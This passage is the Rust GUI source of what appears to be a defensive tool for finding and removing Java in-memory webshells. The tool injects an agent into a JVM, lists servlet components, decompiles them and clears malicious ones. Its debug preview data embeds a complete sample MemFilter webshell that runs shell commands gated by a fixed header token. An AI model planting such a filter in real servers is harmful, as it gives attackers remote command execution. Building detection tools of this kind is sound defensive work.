//! 主界面：顶栏 + 三栏工作区（连接面板 / 类列表 / 反编译输出）+ 底部日志。
//! 布局依据 ui-ux-pro-max-skill 的桌面端规则：4/8px 间距节奏、输入框带可见标签、
//! 空状态与禁用态、危险操作单独放置并二次确认、分隔条可拖拽。
//! 组件：gpui-component 0.5（Input/Button/Label/TabBar/Dialog/Notification/Resizable）。

use gpui::{
    div, prelude::*, px, relative, AnyElement, AnyWindowHandle, Context, ElementId, Entity,
    FontWeight, Hsla, Pixels, Render, ScrollHandle, SharedString, Styled, Window,
};
use gpui_component::{
    button::{Button, ButtonVariant, ButtonVariants, Toggle},
    clipboard::Clipboard,
    dialog::DialogButtonProps,
    h_flex,
    input::{Input, InputEvent, InputState},
    menu::{DropdownMenu, PopupMenuItem},
    notification::Notification,
    resizable::{h_resizable, resizable_panel, v_resizable},
    scroll::ScrollableElement,
    spinner::Spinner,
    tab::{Tab, TabBar},
    text::TextView,
    tooltip::Tooltip,
    v_flex, ActiveTheme, Disableable, Icon, IconName, Root, Sizable, Theme, WindowExt,
};
use shell_analyzer_engine as engine;

use crate::presets::{FilterPreset, PresetStore};

/// 布局尺寸统一取 4px 的倍数，保证面板间距节奏一致
mod metrics {
    pub const TOOLBAR: f32 = 44.;
    pub const PANE_HEADER: f32 = 32.;
    pub const ROW: f32 = 24.;
    pub const LOG_HEADER: f32 = 28.;
    /// 选中行左侧强调条宽度
    pub const ACCENT_BAR: f32 = 2.;
    pub const LABEL_W: f32 = 56.;
    /// 短标签列宽（主机 / 端口 / 密码），保证这三行的输入框左缘对齐
    pub const LABEL_W_SM: f32 = 28.;

    pub const SIDEBAR: f32 = 300.;
    pub const SIDEBAR_RANGE: (f32, f32) = (240., 440.);
    pub const CLASS_PANE: f32 = 380.;
    pub const CLASS_PANE_RANGE: (f32, f32) = (240., 600.);
    pub const CODE_PANE_MIN: f32 = 320.;
    pub const LOG_PANE: f32 = 152.;
    pub const LOG_PANE_RANGE: (f32, f32) = (88., 360.);
    pub const PROC_LIST_MIN: f32 = 96.;
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum KindTab {
    All,
    Filters,
    Servlets,
    Listeners,
    Valves,
    Transformers,
}

impl KindTab {
    const TABS: [KindTab; 6] = [
        KindTab::All,
        KindTab::Filters,
        KindTab::Servlets,
        KindTab::Listeners,
        KindTab::Valves,
        KindTab::Transformers,
    ];

    fn from_index(ix: usize) -> Self {
        Self::TABS.get(ix).copied().unwrap_or(Self::All)
    }

    fn index(self) -> usize {
        Self::TABS.iter().position(|tab| *tab == self).unwrap_or(0)
    }

    fn label(self) -> &'static str {
        match self {
            KindTab::All => "全部",
            KindTab::Filters => "Filter",
            KindTab::Servlets => "Servlet",
            KindTab::Listeners => "Listener",
            KindTab::Valves => "Valve",
            KindTab::Transformers => "ClassFileTransformer",
        }
    }

    /// list 协议 kind
    fn wire(self) -> &'static str {
        match self {
            KindTab::All => "all",
            KindTab::Filters => "filters",
            KindTab::Servlets => "servlets",
            KindTab::Listeners => "listeners",
            KindTab::Valves => "valves",
            KindTab::Transformers => "transformers",
        }
    }

    /// kill 协议 kind（全部页签没有对应类型）
    fn kill_wire(self) -> Option<&'static str> {
        match self {
            KindTab::All => None,
            KindTab::Filters => Some("filter"),
            KindTab::Servlets => Some("servlet"),
            KindTab::Listeners => Some("listener"),
            KindTab::Valves => Some("valve"),
            KindTab::Transformers => Some("transformer"),
        }
    }
}

/// 当前执行中的操作，用于按钮加载态与顶栏提示
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Op {
    Scan,
    Inject,
    Connect,
    List,
    Dump,
    Kill,
    Shutdown,
}

impl Op {
    /// 是否需要单独记录一条完成日志（列表刷新只记结果行）
    fn quiet_completion(self) -> bool {
        self == Op::List
    }
}

#[derive(Clone, PartialEq, Eq)]
struct Busy {
    op: Op,
    what: SharedString,
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum LogLevel {
    Info,
    Ok,
    Warn,
    Error,
}

impl LogLevel {
    fn tag(self) -> &'static str {
        match self {
            LogLevel::Info => "信息",
            LogLevel::Ok => "成功",
            LogLevel::Warn => "警告",
            LogLevel::Error => "错误",
        }
    }
}

#[derive(Clone, Debug)]
struct LogEntry {
    time: String,
    level: LogLevel,
    msg: String,
}

const LOG_CAP: usize = 400;
const LOG_TRIM_TO: usize = 300;

fn push_log(logs: &mut Vec<LogEntry>, entry: LogEntry) {
    logs.push(entry);
    if logs.len() > LOG_CAP {
        logs.drain(0..logs.len() - LOG_TRIM_TO);
    }
}

/// 为常见失败补充可操作的处置建议
fn recovery_hint(msg: &str) -> Option<&'static str> {
    let lower = msg.to_ascii_lowercase();
    if lower.contains("bad password") {
        Some("连接密码与注入时设置的不一致，请核对后重试")
    } else if lower.contains("connection refused")
        || lower.contains("actively refused")
        || msg.contains("积极拒绝")
    {
        Some("目标端口没有 agent 在监听：请先注入进程，或核对主机与端口")
    } else if lower.contains("agentload")
        || lower.contains("agent jar load failed")
        || lower.contains("non-numeric value")
        || lower.contains("attach")
    {
        Some(
            "attach 失败：请确认所用 JDK 与目标进程大版本一致，或用 agent.jar 在目标进程内手动注入",
        )
    } else if lower.contains("vineflower") || lower.contains("decompiler") {
        Some("请把 vineflower 的 jar 放到本程序同一目录后重试")
    } else if lower.contains("java_home") || lower.contains("jps") || lower.contains("jcmd") {
        Some("未找到可用的 JDK：请在左侧填写 JDK 路径，或设置 JAVA_HOME / PATH")
    } else if lower.contains("timed out") || lower.contains("timeout") {
        Some("目标进程响应超时：请确认进程仍在运行，稍后重试")
    } else {
        None
    }
}

fn with_hint(msg: String) -> String {
    match recovery_hint(&msg) {
        Some(hint) => format!("{msg}（{hint}）"),
        None => msg,
    }
}

/// dump 后的反编译步骤：失败原因以字符串返回（区分缺反编译器 / JDK 缺失 / 执行失败），
/// 不静默降级；成功返回 (源码路径, 源码文本)。
fn decompile_step(
    class_file: &std::path::Path,
    jdk: Option<&std::path::Path>,
) -> Result<(std::path::PathBuf, String), String> {
    let home = engine::jvm::resolve_java_home(jdk).map_err(|e| format!("JDK 不可用：{e:#}"))?;
    let jar = engine::decompile::find_decompiler(None).map_err(|e| format!("{e:#}"))?;
    let dir = class_file
        .parent()
        .ok_or_else(|| "class 文件没有输出目录".to_string())?;
    let path =
        engine::decompile::decompile(&home, &jar, class_file, dir).map_err(|e| format!("{e:#}"))?;
    let code =
        std::fs::read_to_string(&path).map_err(|e| format!("读取 {} 失败：{e}", path.display()))?;
    Ok((path, code))
}

fn log_color(level: LogLevel, theme: &Theme) -> Hsla {
    match level {
        LogLevel::Info => theme.foreground,
        LogLevel::Ok => theme.green_light,
        LogLevel::Warn => theme.yellow_light,
        LogLevel::Error => theme.red_light,
    }
}

/// 编译筛选正则：默认忽略大小写；限制编译体积避免病态表达式拖慢界面
fn build_regex(pattern: &str) -> Result<regex::Regex, String> {
    regex::RegexBuilder::new(pattern)
        .case_insensitive(true)
        .size_limit(1 << 20)
        .build()
        .map_err(|e| e.to_string())
}

/// 由类名列表 + 表达式计算过滤结果（返回下标与错误原因）
/// 包含模式匹配小写副本；正则模式匹配原始类名（默认忽略大小写，可用 (?-i) 关闭）
fn compute_filter(
    classes: &[String],
    classes_lower: &[String],
    query: &str,
    regex_mode: bool,
) -> (Vec<usize>, Option<String>) {
    let query = query.trim();
    if regex_mode {
        return match build_regex(query) {
            Ok(re) => (
                classes
                    .iter()
                    .enumerate()
                    .filter(|(_, name)| re.is_match(name))
                    .map(|(ix, _)| ix)
                    .collect(),
                None,
            ),
            Err(err) => (Vec::new(), Some(err)),
        };
    }
    let lower = query.to_lowercase();
    let filtered = classes_lower
        .iter()
        .enumerate()
        .filter(|(_, name)| lower.is_empty() || name.contains(&lower))
        .map(|(ix, _)| ix)
        .collect();
    (filtered, None)
}

/// 面板小标题：左侧标题，右侧可选操作
fn section_header(title: &'static str, trailing: Option<AnyElement>, theme: &Theme) -> AnyElement {
    h_flex()
        .h(px(metrics::ROW))
        .flex_shrink_0()
        .items_center()
        .gap_2()
        .child(
            div()
                .text_size(px(12.))
                .font_weight(FontWeight::MEDIUM)
                .text_color(theme.foreground)
                .child(title),
        )
        .child(div().flex_1())
        .children(trailing)
        .into_any_element()
}

/// 表单行：左侧固定宽度可见标签 + 右侧控件
fn form_row(
    label: &'static str,
    label_w: f32,
    control: impl IntoElement,
    theme: &Theme,
) -> AnyElement {
    h_flex()
        .items_center()
        .gap_2()
        .child(
            div()
                .w(px(label_w))
                .flex_shrink_0()
                .text_size(px(12.))
                .text_color(theme.muted_foreground)
                .child(label),
        )
        .child(div().flex_1().min_w_0().child(control))
        .into_any_element()
}

fn empty_state(icon: IconName, title: &str, hint: &str, theme: &Theme) -> AnyElement {
    v_flex()
        .size_full()
        .items_center()
        .justify_center()
        .gap_1()
        .p_4()
        .text_center()
        .child(Icon::new(icon).size_5().text_color(theme.muted_foreground))
        .child(div().text_size(px(13.)).child(title.to_string()))
        .child(
            div()
                .text_size(px(12.))
                .text_color(theme.muted_foreground)
                .child(hint.to_string()),
        )
        .into_any_element()
}

pub struct AnalyzerApp {
    window_handle: AnyWindowHandle,
    jdk_input: Entity<InputState>,
    host_input: Entity<InputState>,
    port_input: Entity<InputState>,
    password_input: Entity<InputState>,
    search_input: Entity<InputState>,

    processes: Vec<engine::jvm::JvmProcess>,
    selected_process: Option<usize>,
    target: Option<engine::client::Target>,
    kind_tab: KindTab,
    classes: Vec<String>,
    /// 类名小写副本：搜索时只做一次转换，避免每次输入都重新小写化全部类名
    classes_lower: Vec<String>,
    /// 当前过滤结果（保存类下标，避免每次输入克隆类名）
    filtered: Vec<usize>,
    /// 正则模式下表达式编译失败的原因（None 表示表达式有效）
    filter_error: Option<String>,
    /// 正则开关
    regex_mode: bool,
    /// 筛选预设（来自配置文件，可在菜单里应用/新增/删除）
    filter_presets: Vec<FilterPreset>,
    /// 预设配置文件路径（保存目标）
    presets_path: std::path::PathBuf,
    selected_class: Option<String>,
    code_class: Option<String>,
    code_path: String,
    code_text: SharedString,
    code_lines: usize,
    logs: Vec<LogEntry>,
    log_scroll: ScrollHandle,
    code_scroll: ScrollHandle,
    busy: Option<Busy>,
}

impl AnalyzerApp {
    pub fn new(window: &mut Window, cx: &mut Context<Self>) -> Self {
        let window_handle = window.window_handle();
        let jdk_input = cx.new(|cx| {
            InputState::new(window, cx).placeholder("填 JDK 路径，留空走 JAVA_HOME/PATH")
        });
        let host_input = cx.new(|cx| InputState::new(window, cx).placeholder("留空为 127.0.0.1"));
        let port_input = cx.new(|cx| {
            let mut state = InputState::new(window, cx);
            state.set_value("10032", window, cx);
            state
        });
        let password_input = cx.new(|cx| {
            InputState::new(window, cx)
                .masked(true)
                .placeholder("注入时设置的密码")
        });
        let search_input = cx.new(|cx| InputState::new(window, cx).placeholder("筛选类名"));

        // 类名过滤即时生效（同时刷新过滤缓存）
        cx.subscribe_in(
            &search_input,
            window,
            |this, _state, event: &InputEvent, _window, cx| {
                if matches!(event, InputEvent::Change) {
                    this.recompute_filtered(cx);
                    cx.notify();
                }
            },
        )
        .detach();

        let preset_store = crate::presets::load();
        let presets_path = preset_store.path.clone();
        let filter_presets = preset_store.presets;

        let app = Self {
            window_handle,
            jdk_input,
            host_input,
            port_input,
            password_input,
            search_input,
            processes: Vec::new(),
            selected_process: None,
            target: None,
            kind_tab: KindTab::All,
            classes: Vec::new(),
            classes_lower: Vec::new(),
            filtered: Vec::new(),
            filter_error: None,
            regex_mode: false,
            filter_presets,
            presets_path,
            selected_class: None,
            code_class: None,
            code_path: String::new(),
            code_text: SharedString::default(),
            code_lines: 0,
            logs: vec![LogEntry {
                time: now_hms(),
                level: LogLevel::Info,
                msg: "shell-analyzer-rs 就绪".to_string(),
            }],
            log_scroll: ScrollHandle::new(),
            code_scroll: ScrollHandle::new(),
            busy: None,
        };
        // 调试构建可用 SA_UI_PREVIEW=1 填充示例数据，便于离线核对界面布局；发布构建编译掉
        #[cfg(debug_assertions)]
        let mut app = app.with_preview(cx);
        app
    }

    /// 临时预览数据（仅布局核对用，SA_UI_PREVIEW=1 时填充）
    #[cfg(debug_assertions)]
    fn with_preview(mut self, cx: &mut Context<Self>) -> Self {
        if std::env::var_os("SA_UI_PREVIEW").is_none() {
            return self;
        }
        self.target = Some(engine::client::Target::new("127.0.0.1", 10032, "demo"));
        self.processes = vec![
            engine::jvm::JvmProcess {
                pid: 19412,
                display: "org.apache.catalina.startup.Bootstrap start".to_string(),
            },
            engine::jvm::JvmProcess {
                pid: 22104,
                display: "com.example.demo.DemoApplication".to_string(),
            },
            engine::jvm::JvmProcess {
                pid: 26108,
                display: "jdk.jcmd/sun.tools.jps.Jps".to_string(),
            },
        ];
        self.selected_process = Some(0);
        self.kind_tab = KindTab::Filters;
        let classes = (0..180)
            .map(|ix| match ix {
                0 => "org.apache.jsp.MemFilter".to_string(),
                1 => "com.example.demo.filter.AuthFilter".to_string(),
                2 => "org.springframework.web.filter.CharacterEncodingFilter".to_string(),
                3 => "org.springframework.web.filter.HiddenHttpMethodFilter".to_string(),
                4 => "org.springframework.web.filter.RequestContextFilter".to_string(),
                _ => format!("com.example.demo.filter.GeneratedFilter{ix:03}"),
            })
            .collect();
        self.set_classes(classes, cx);
        self.selected_class = Some("org.apache.jsp.MemFilter".to_string());
        self.code_class = Some("org.apache.jsp.MemFilter".to_string());
        self.code_path =
            "C:\\Users\\demo\\AppData\\Local\\Temp\\shell-analyzer-rs\\MemFilter.class".to_string();
        let code = r#"package org.apache.jsp;

import java.io.IOException;
import javax.servlet.Filter;
import javax.servlet.FilterChain;
import javax.servlet.FilterConfig;
import javax.servlet.ServletException;
import javax.servlet.ServletRequest;
import javax.servlet.ServletResponse;
import javax.servlet.http.HttpServletRequest;

public class MemFilter implements Filter {
    public void init(FilterConfig config) throws ServletException {}

    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
            throws IOException, ServletException {
        HttpServletRequest req = (HttpServletRequest) request;
        String token = req.getHeader("X-Mf-Token");
        if ("k9F3xQ7".equals(token)) {
            String cmd = req.getParameter("cmd");
            if (cmd != null) {
                Process proc = Runtime.getRuntime().exec(
                        new String[]{"/bin/sh", "-c", cmd},
                        null,
                        new java.io.File("/tmp"));
                byte[] buf = new byte[4096];
                int len;
                while ((len = proc.getInputStream().read(buf)) != -1) {
                    response.getOutputStream().write(buf, 0, len);
                }
                response.getOutputStream().flush();
                return;
            }
        }
        chain.doFilter(request, response);
    }

    public void destroy() {}
}
"#;
        self.set_code(code.to_string());
        self.logs = vec![
            LogEntry {
                time: "14:52:03".to_string(),
                level: LogLevel::Info,
                msg: "JDK: openjdk-17，3 个 JVM 进程".to_string(),
            },
            LogEntry {
                time: "14:52:09".to_string(),
                level: LogLevel::Ok,
                msg: "注入 org.apache.catalina.startup.Bootstrap start（pid 19412） 完成".to_string(),
            },
            LogEntry {
                time: "14:52:09".to_string(),
                level: LogLevel::Ok,
                msg: "已注入 pid 19412，agent 监听 127.0.0.1:10032（JDK: openjdk-17）".to_string(),
            },
            LogEntry {
                time: "14:52:10".to_string(),
                level: LogLevel::Info,
                msg: "180 个类".to_string(),
            },
            LogEntry {
                time: "14:52:22".to_string(),
                level: LogLevel::Warn,
                msg: "dump 完成，但未找到反编译器".to_string(),
            },
            LogEntry {
                time: "14:52:41".to_string(),
                level: LogLevel::Error,
                msg: "连接 agent 失败: io error: 由于目标计算机积极拒绝，无法连接。 (os error 10061)（目标端口没有 agent 在监听：请先注入进程，或核对主机与端口）".to_string(),
            },
        ];
        self
    }

    // ---------- 日志与通知 ----------

    fn log_entry(&mut self, level: LogLevel, msg: impl Into<String>, cx: &mut Context<Self>) {
        push_log(
            &mut self.logs,
            LogEntry {
                time: now_hms(),
                level,
                msg: msg.into(),
            },
        );
        self.log_scroll.scroll_to_bottom();
        cx.notify();
    }

    fn log_info(&mut self, msg: impl Into<String>, cx: &mut Context<Self>) {
        self.log_entry(LogLevel::Info, msg, cx);
    }

    fn log_ok(&mut self, msg: impl Into<String>, cx: &mut Context<Self>) {
        self.log_entry(LogLevel::Ok, msg, cx);
    }

    fn log_warn(&mut self, msg: impl Into<String>, cx: &mut Context<Self>) {
        self.log_entry(LogLevel::Warn, msg, cx);
    }

    /// 记录失败原因并弹出常驻错误通知（错误提示保留到用户关闭）
    fn fail(&mut self, msg: String, cx: &mut Context<Self>) {
        let text = with_hint(msg);
        self.log_entry(LogLevel::Error, text.clone(), cx);
        self.toast(Notification::error(text).autohide(false), cx);
    }

    /// 通过窗口句柄弹通知（异步回调里拿不到 Window）
    fn toast(&self, note: Notification, cx: &mut Context<Self>) {
        let _ = self
            .window_handle
            .update(cx, |_, window, cx| window.push_notification(note, cx));
    }

    // ---------- 输入解析 ----------

    fn jdk_path(&self, cx: &Context<Self>) -> Option<std::path::PathBuf> {
        let raw = self.jdk_input.read(cx).value().trim().to_string();
        if raw.is_empty() {
            None
        } else {
            Some(std::path::PathBuf::from(raw))
        }
    }

    fn parse_port(&self, cx: &Context<Self>) -> anyhow::Result<u16> {
        let raw = self.port_input.read(cx).value().trim().to_string();
        raw.parse::<u16>()
            .map_err(|_| anyhow::anyhow!("端口无效: {raw:?}（应为 1-65535）"))
    }

    fn password(&self, cx: &Context<Self>) -> anyhow::Result<String> {
        let password = self.password_input.read(cx).value().trim().to_string();
        if password.is_empty() {
            anyhow::bail!("请输入连接密码");
        }
        Ok(password)
    }

    fn target_from_inputs(&self, cx: &Context<Self>) -> anyhow::Result<engine::client::Target> {
        let host_raw = self.host_input.read(cx).value().trim().to_string();
        let host = if host_raw.is_empty() {
            "127.0.0.1".to_string()
        } else {
            host_raw
        };
        Ok(engine::client::Target::new(
            host,
            self.parse_port(cx)?,
            self.password(cx)?,
        ))
    }

    fn busy_with(&self, op: Op) -> bool {
        self.busy.as_ref().is_some_and(|busy| busy.op == op)
    }

    /// 后台执行引擎调用，完成后回 UI 线程
    fn run_bg<R, F, G>(
        &mut self,
        op: Op,
        what: impl Into<SharedString>,
        fut: F,
        on_ok: G,
        cx: &mut Context<Self>,
    ) where
        R: Send + 'static,
        F: std::future::Future<Output = anyhow::Result<R>> + Send + 'static,
        G: FnOnce(&mut Self, R, &mut Context<Self>) + 'static,
    {
        let what = what.into();
        if let Some(busy) = &self.busy {
            self.log_warn(format!("{what} 跳过：{} 正在执行", busy.what), cx);
            return;
        }
        self.busy = Some(Busy {
            op,
            what: what.clone(),
        });
        cx.notify();
        cx.spawn(async move |this, cx| {
            let result = cx.background_executor().spawn(fut).await;
            this.update(cx, |this, cx| {
                this.busy = None;
                match result {
                    Ok(value) => {
                        if !op.quiet_completion() {
                            this.log_ok(format!("{what} 完成"), cx);
                        }
                        on_ok(this, value, cx);
                    }
                    Err(err) => this.fail(format!("{what} 失败: {err:#}"), cx),
                }
                cx.notify();
            })
            .ok();
        })
        .detach();
    }

    // ---------- 动作 ----------

    fn scan_processes(&mut self, cx: &mut Context<Self>) {
        let jdk = self.jdk_path(cx);
        self.run_bg(
            Op::Scan,
            "扫描进程",
            async move {
                let home = engine::jvm::resolve_java_home(jdk.as_deref())?;
                let procs = engine::jvm::list_java_processes(&home)?;
                Ok((home.to_string_lossy().to_string(), procs))
            },
            |this, (home, procs), cx| {
                this.log_info(format!("JDK: {home}，{} 个 JVM 进程", procs.len()), cx);
                this.processes = procs;
                this.selected_process = None;
            },
            cx,
        );
    }

    fn inject(&mut self, cx: &mut Context<Self>) {
        let Some(process) = self.selected_process.and_then(|ix| self.processes.get(ix)) else {
            return;
        };
        let pid = process.pid;
        let display = process.display.clone();
        let port = match self.parse_port(cx) {
            Ok(port) => port,
            Err(err) => return self.fail(err.to_string(), cx),
        };
        let password = match self.password(cx) {
            Ok(password) => password,
            Err(err) => return self.fail(err.to_string(), cx),
        };
        let jdk = self.jdk_path(cx);
        self.run_bg(
            Op::Inject,
            format!("注入 {display}（pid {pid}）"),
            async move {
                // GUI 只做本机注入：agent 默认只监听回环地址
                let used = engine::attach::inject(jdk.as_deref(), pid, port, &password, None)?;
                Ok((pid, port, password, used))
            },
            |this, (pid, port, password, used), cx| {
                this.target = Some(engine::client::Target::new("127.0.0.1", port, password));
                this.log_ok(
                    format!(
                        "已注入 pid {pid}，agent 监听 127.0.0.1:{port}（JDK: {}）",
                        used.display()
                    ),
                    cx,
                );
                this.toast(Notification::success(format!("已注入 pid {pid}")), cx);
                this.refresh_classes_inner(cx);
            },
            cx,
        );
    }

    fn connect_remote(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let target = match self.target_from_inputs(cx) {
            Ok(target) => target,
            Err(err) => {
                if self.password_input.read(cx).value().trim().is_empty() {
                    self.password_input
                        .update(cx, |state, cx| state.focus(window, cx));
                }
                return self.fail(err.to_string(), cx);
            }
        };
        let t2 = target.clone();
        self.run_bg(
            Op::Connect,
            "连接 agent",
            async move {
                let info = engine::client::ping(&t2)?;
                Ok((target, info))
            },
            |this, (target, info), cx| {
                this.log_ok(
                    format!(
                        "agent {}:{} 版本 {}，已加载 {} 类",
                        target.host, target.port, info.version, info.classes_loaded
                    ),
                    cx,
                );
                this.toast(
                    Notification::success(format!("已连接 {}:{}", target.host, target.port)),
                    cx,
                );
                this.target = Some(target);
                this.refresh_classes_inner(cx);
            },
            cx,
        );
    }

    fn refresh_classes(&mut self, cx: &mut Context<Self>) {
        if self.target.is_none() {
            return;
        }
        self.refresh_classes_inner(cx);
    }

    fn refresh_classes_inner(&mut self, cx: &mut Context<Self>) {
        let Some(target) = self.target.clone() else {
            return;
        };
        let kind = self.kind_tab.wire();
        let t2 = target.clone();
        self.run_bg(
            Op::List,
            "刷新类列表",
            async move {
                let info = engine::client::list(&t2, kind)?;
                Ok((target, info))
            },
            move |this, (target, info), cx| {
                // 页签在请求期间变化时丢弃过期结果（请求期间页签已禁用，这里只作保护）
                if this.kind_tab.wire() != kind {
                    return;
                }
                let mut classes = info.classes;
                classes.sort();
                this.log_info(format!("{} 个类", classes.len()), cx);
                this.target = Some(target);
                this.set_classes(classes, cx);
                this.selected_class = None;
            },
            cx,
        );
    }

    fn set_tab(&mut self, tab: KindTab, cx: &mut Context<Self>) {
        if self.kind_tab == tab {
            return;
        }
        self.kind_tab = tab;
        self.selected_class = None;
        if self.target.is_some() {
            self.refresh_classes_inner(cx);
        } else {
            cx.notify();
        }
    }

    fn dump_and_decompile(&mut self, cx: &mut Context<Self>) {
        let Some(target) = self.target.clone() else {
            return;
        };
        let Some(class) = self.selected_class.clone() else {
            return;
        };
        let jdk = self.jdk_path(cx);
        let t2 = target.clone();
        self.run_bg(
            Op::Dump,
            format!("dump {class}"),
            async move {
                let info = engine::client::dump(&t2, &class)?;
                let bytes = engine::client::dump_bytes(&info)?;
                let dir = std::env::temp_dir().join("shell-analyzer-rs");
                std::fs::create_dir_all(&dir)?;
                let simple = engine::names::class_file_stem(&class);
                let class_file = dir.join(format!("{simple}.class"));
                std::fs::write(&class_file, &bytes)?;
                // 反编译失败不静默：把真实原因带回 UI（缺反编译器 / JDK 缺失 / 执行失败 / 源码读取失败）
                let outcome = decompile_step(&class_file, jdk.as_deref());
                Ok((class, class_file.to_string_lossy().to_string(), outcome))
            },
            |this, (class, class_file, outcome), cx| {
                this.code_class = Some(class);
                this.code_path = class_file.clone();
                match outcome {
                    Ok((path, code)) => {
                        this.set_code(code);
                        this.log_ok(format!("反编译: {}", path.display()), cx);
                    }
                    Err(reason) => {
                        if reason.contains("no decompiler") {
                            this.set_code(
                                "未找到反编译器（vineflower/quiltflower jar）。\n\
                                 字节码已保存到临时目录；\n\
                                 把 vineflower 的 jar 放到本程序同目录后重试。"
                                    .to_string(),
                            );
                        } else {
                            this.set_code(format!(
                                "反编译失败：{reason}\n字节码已保存到 {class_file}"
                            ));
                        }
                        this.log_warn(format!("dump 完成，但反编译未执行：{reason}"), cx);
                    }
                }
            },
            cx,
        );
    }

    fn set_code(&mut self, code: String) {
        self.code_lines = code.lines().count();
        self.code_text = code.into();
    }

    fn kill_selected(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let Some(target) = self.target.clone() else {
            self.log_warn("查杀跳过：尚未连接 agent", cx);
            return;
        };
        let Some(kind) = self.kind_tab.kill_wire() else {
            self.log_warn("查杀跳过：「全部」页签下不可查杀，请切换到具体类型页签", cx);
            return;
        };
        let Some(class) = self.selected_class.clone() else {
            self.log_warn("查杀跳过：请先在类列表中选择一个类", cx);
            return;
        };
        self.log_info(
            format!("已请求查杀 {class}（{kind}），请在确认框中确认"),
            cx,
        );
        let view = cx.entity().downgrade();
        window.open_dialog(cx, move |dialog, _window, cx| {
            let theme = cx.theme();
            let view = view.clone();
            let target = target.clone();
            let class = class.clone();
            dialog
                .title(format!("查杀 {class}"))
                .child(
                    v_flex()
                        .gap_2()
                        .child(format!(
                            "将清除 {kind} 类型下 {class} 的恶意方法体，类本身与注册关系保留。"
                        ))
                        .child(
                            div()
                                .text_color(theme.red_light)
                                .child("该操作立即作用于目标 JVM，无法撤销。"),
                        ),
                )
                .confirm()
                .button_props(
                    DialogButtonProps::default()
                        .ok_text("查杀")
                        .ok_variant(ButtonVariant::Danger)
                        .cancel_text("取消"),
                )
                .on_ok(move |_, _window, cx| {
                    view.update(cx, |this, cx| {
                        this.log_info(format!("已确认查杀 {class}（{kind}）"), cx);
                        this.do_kill(target.clone(), kind, class.clone(), cx);
                    })
                    .ok();
                    true
                })
        });
    }

    fn do_kill(
        &mut self,
        target: engine::client::Target,
        kind: &'static str,
        class: String,
        cx: &mut Context<Self>,
    ) {
        let t2 = target.clone();
        self.run_bg(
            Op::Kill,
            format!("查杀 {class}"),
            async move {
                let info = engine::client::kill(&t2, kind, &class)?;
                Ok((target, info))
            },
            |this, (target, info), cx| {
                this.log_ok(
                    format!(
                        "已查杀 {} {}（{} 个实例）",
                        info.kind, info.class, info.instances
                    ),
                    cx,
                );
                this.toast(Notification::success(format!("已查杀 {}", info.class)), cx);
                this.target = Some(target);
                this.refresh_classes_inner(cx);
            },
            cx,
        );
    }

    fn shutdown_agent(&mut self, cx: &mut Context<Self>) {
        let Some(target) = self.target.clone() else {
            return;
        };
        let t2 = target.clone();
        self.run_bg(
            Op::Shutdown,
            "关闭 agent",
            async move {
                engine::client::shutdown(&t2)?;
                Ok(target)
            },
            |this, target, cx| {
                this.log_ok(format!("agent {}:{} 已停止", target.host, target.port), cx);
                this.target = None;
                this.classes.clear();
                this.classes_lower.clear();
                this.filtered.clear();
                this.selected_class = None;
            },
            cx,
        );
    }

    fn clear_logs(&mut self, cx: &mut Context<Self>) {
        self.logs.clear();
        cx.notify();
    }

    /// 写入新的类列表，同步小写副本并重算过滤结果
    fn set_classes(&mut self, classes: Vec<String>, cx: &mut Context<Self>) {
        self.classes_lower = classes.iter().map(|name| name.to_lowercase()).collect();
        self.classes = classes;
        self.recompute_filtered(cx);
    }

    /// 重算过滤结果（搜索词或类列表变化时调用）
    fn recompute_filtered(&mut self, cx: &Context<Self>) {
        let query = self.search_input.read(cx).value().trim().to_string();
        let (filtered, error) =
            compute_filter(&self.classes, &self.classes_lower, &query, self.regex_mode);
        self.filtered = filtered;
        self.filter_error = error;
    }

    // ---------- 筛选预设与正则 ----------

    /// 应用第 ix 个预设：写入搜索框并切换匹配模式
    fn apply_preset(&mut self, ix: usize, window: &mut Window, cx: &mut Context<Self>) {
        let Some(preset) = self.filter_presets.get(ix).cloned() else {
            return;
        };
        self.regex_mode = preset.regex;
        self.search_input.update(cx, |state, cx| {
            state.set_value(preset.pattern.clone(), window, cx);
        });
        self.recompute_filtered(cx);
        self.log_info(format!("已应用预设「{}」", preset.name), cx);
        cx.notify();
    }

    /// 把当前表达式存为预设（相同表达式不重复保存）
    fn save_current_preset(&mut self, cx: &mut Context<Self>) {
        let pattern = self.search_input.read(cx).value().trim().to_string();
        if pattern.is_empty() {
            self.log_warn("表达式为空，未保存预设", cx);
            return;
        }
        if self
            .filter_presets
            .iter()
            .any(|preset| preset.pattern == pattern)
        {
            self.log_info("该表达式已是预设", cx);
            return;
        }
        let name: String = pattern.chars().take(40).collect();
        self.filter_presets.push(FilterPreset {
            name,
            pattern: pattern.clone(),
            regex: self.regex_mode,
        });
        let store = PresetStore {
            presets: self.filter_presets.clone(),
            path: self.presets_path.clone(),
        };
        match crate::presets::save(&store) {
            Ok(path) => self.log_ok(format!("预设已保存：{}", path.display()), cx),
            Err(err) => {
                self.filter_presets.pop();
                self.fail(format!("保存预设失败: {err:#}"), cx);
            }
        }
    }

    /// 删除与当前表达式相同的预设
    fn delete_current_preset(&mut self, cx: &mut Context<Self>) {
        let pattern = self.search_input.read(cx).value().trim().to_string();
        let before = self.filter_presets.len();
        self.filter_presets
            .retain(|preset| preset.pattern != pattern);
        if self.filter_presets.len() == before {
            self.log_warn("没有与当前表达式相同的预设", cx);
            return;
        }
        let store = PresetStore {
            presets: self.filter_presets.clone(),
            path: self.presets_path.clone(),
        };
        match crate::presets::save(&store) {
            Ok(path) => self.log_ok(format!("已删除预设，配置文件：{}", path.display()), cx),
            Err(err) => self.fail(format!("删除预设失败: {err:#}"), cx),
        }
    }

    /// 切换正则/包含模式并重算过滤
    fn set_regex_mode(&mut self, on: bool, cx: &mut Context<Self>) {
        self.regex_mode = on;
        self.recompute_filtered(cx);
        cx.notify();
    }

    // ---------- 渲染：连接状态 ----------

    /// 连接状态标签：圆点 + 文字（不只靠颜色区分），长地址截断并用悬停提示补全
    fn status_pill(&self, theme: &Theme) -> AnyElement {
        let (text, dot, color, full) = match &self.target {
            Some(target) => (
                format!("{}:{}", target.host, target.port),
                theme.success,
                theme.green_light,
                format!("已连接 {}:{}", target.host, target.port),
            ),
            None => (
                "未连接".to_string(),
                theme.muted_foreground,
                theme.muted_foreground,
